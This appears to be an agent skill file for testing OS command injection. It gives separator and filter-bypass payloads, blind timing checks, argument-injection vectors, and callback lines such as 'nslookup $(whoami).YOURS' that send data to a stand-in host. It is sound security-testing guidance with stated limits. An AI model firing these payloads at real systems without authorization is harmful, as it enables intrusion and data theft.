---
name: command-injection
description: "OS command injection testing. Use when input may reach a shell (ping/nslookup/host, image/PDF/convert, exec/system calls, filenames, archive/export features) — including blind cases."
metadata:
  user-invocable: "true"
---

# Command Injection

## Start here

Use when a value of yours may end up in a command line: ping, nslookup, whois, convert, video or PDF, backup, export,
archive, git or ssh address, a file's name, the settings of an admin page.

Find it
1. Send the normal value twice and note the answer and its time. Keep the normal value in front of every payload.
2. Separators, one per request (URL-encode ; & | and + in a form or an address):
   8.8.8.8;id   8.8.8.8|id   8.8.8.8&&id   8.8.8.8||id   8.8.8.8%0aid   $(id)   `id`      Windows: &whoami   |whoami
3. In quotes: close them first: ";id;"   ';id;'   In "..." also $(id) without closing anything.
4. Output can't be seen? A sum shows that it ran and was not only repeated: ;echo q7x$((48211*7)) gives q7x337477.
5. Still nothing: time. ;sleep 0 then ;sleep 5, and both once more. The delay must follow the number.
   Windows: &ping -n 6 127.0.0.1 (5 seconds).
6. No delay either (it may run in the background): a callback, ;curl http://YOURS/ or ;nslookup NAME.YOURS
   In osm: prove_callback. A target without a way out can't call: that says nothing.
In osm, prove_injection (kind command) does steps 2 to 5 for one parameter.

Nothing works with ; | $( )? Maybe no shell runs at all
- The program is then started directly, and your value is one argument. Try one that starts with - , harmless first:
  --help, --version, -h. The program's help text or a new error is the sign. See "Argument injection" below.

A filter in the way: find out what it refuses, one character at a time
- Space: ${IFS}   {cat,/etc/hostname}   cat</etc/hostname   %09 (tab)
- Word: c''at   c\at   ca$@t   /???/c?t
- Separator: %0a is often forgotten.
- Slash: ${HOME:0:1} (bash). All of it: echo BASE64|base64 -d|sh

Proof
- The result of 48211*7, or the line of id, or a 0/5 s difference that repeats, or the callback with a one-time name.
- Stop there on a real program: no reverse shell, no web shell, no files left, no secrets read. Say as whom it runs.

Do not report
- Your text repeated in the page or in an error: that is no run command. Ask for the sum.
- One slow answer, or the same delay for sleep 0 and sleep 5.
- "sh: 1: xyz: not found" is no proof yet but a strong lead: a shell read your text. Go on there.

## Reference

### No spaces, no slash, broken words

```
cat${IFS}/etc/hostname      {cat,/etc/hostname}      cat</etc/hostname
X=$'cat\x20/etc/hostname'&&$X                 (bash)
;ls%09-al                                     (tab)
ping%CommonProgramFiles:~10,-18%127.0.0.1     (Windows: a space cut out of a variable)
w'h'o'am'i     wh""oami     wh``oami     w\ho\am\i     who$@ami     who$()ami     echo whoami|$0
/???/??t /???/h??t?ame                        (wildcards)
cat ${HOME:0:1}etc${HOME:0:1}hostname         (bash, no slash)
cat `echo -e "\x2f\x65\x74\x63\x2f\x68\x6f\x73\x74\x6e\x61\x6d\x65"`      (bash, hex)
wHoAmi                                        (Windows ignores case)
```

Many systems run sh (dash), not bash: $'..', ${HOME:0:1}, {a,b} and echo -e fail there. Wrap them: bash -c '...'.

### One payload for three contexts (bare, in ' ' and in " ")

```
1;sleep${IFS}5;#${IFS}';sleep${IFS}5;#${IFS}";sleep${IFS}5;#${IFS}
```

### Argument injection

You can't add a command, but an option of the program that runs. List per program:
[Argument Injection Vectors](https://sonarsource.github.io/argument-injection-vectors/)

```
ssh     -oProxyCommand=id x
chrome  --gpu-launcher=id
curl    -o FILE, -K FILE, file:///etc/hostname     tar  --checkpoint=1 --checkpoint-action=exec=id
git     --upload-pack=id (clone, fetch, ls-remote)
find    -exec id ;
```
A program that refuses this takes -- before your value.

### Blind: one bit at a time

```
if [ $(whoami|cut -c1) = r ]; then sleep 5; fi
nslookup $(whoami).YOURS
```

### Windows

```
8.8.8.8&whoami     8.8.8.8&&whoami     8.8.8.8|whoami     8.8.8.8||whoami     %USERNAME% or %OS% filled in = cmd reads it
```

### Tools

- [commix](https://github.com/commixproject/commix): commix -u "http://t/ping?ip=8.8.8.8" -p ip --batch; for a parameter you have
  confirmed. Not --os-shell on a real program.

### In the source

- PHP system, exec, shell_exec, passthru, popen, proc_open, backticks; Python os.system, os.popen, subprocess with shell=True; Node
  child_process.exec (execFile and spawn start no shell); Ruby system("..."), backticks, open("|..."); Java Runtime.exec starts no shell.
- Fix to name in the report: no shell, the arguments as a list, -- before the value, and a list of allowed values.

### References

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection
- https://portswigger.net/web-security/os-command-injection
- https://sonarsource.github.io/argument-injection-vectors/

## Also: Windows quoting, arithmetic, environment
- Windows: a .bat or .cmd started with a list of arguments still goes through cmd.exe (CVE-2024-24576 Rust, CVE-2024-27980 Node). PowerShell takes the curly quotes U+2018 to U+201B as '. A wide quote U+FF02
  can turn into " after the check.
- bash: a value inside [[ $a -gt 0 ]] or $(( )) runs: x[$(sleep 5)]. No ; or | needed.
- Who sets the environment of a child process runs code: BASH_ENV, NODE_OPTIONS, PERL5OPT, RUBYOPT, LD_PRELOAD.
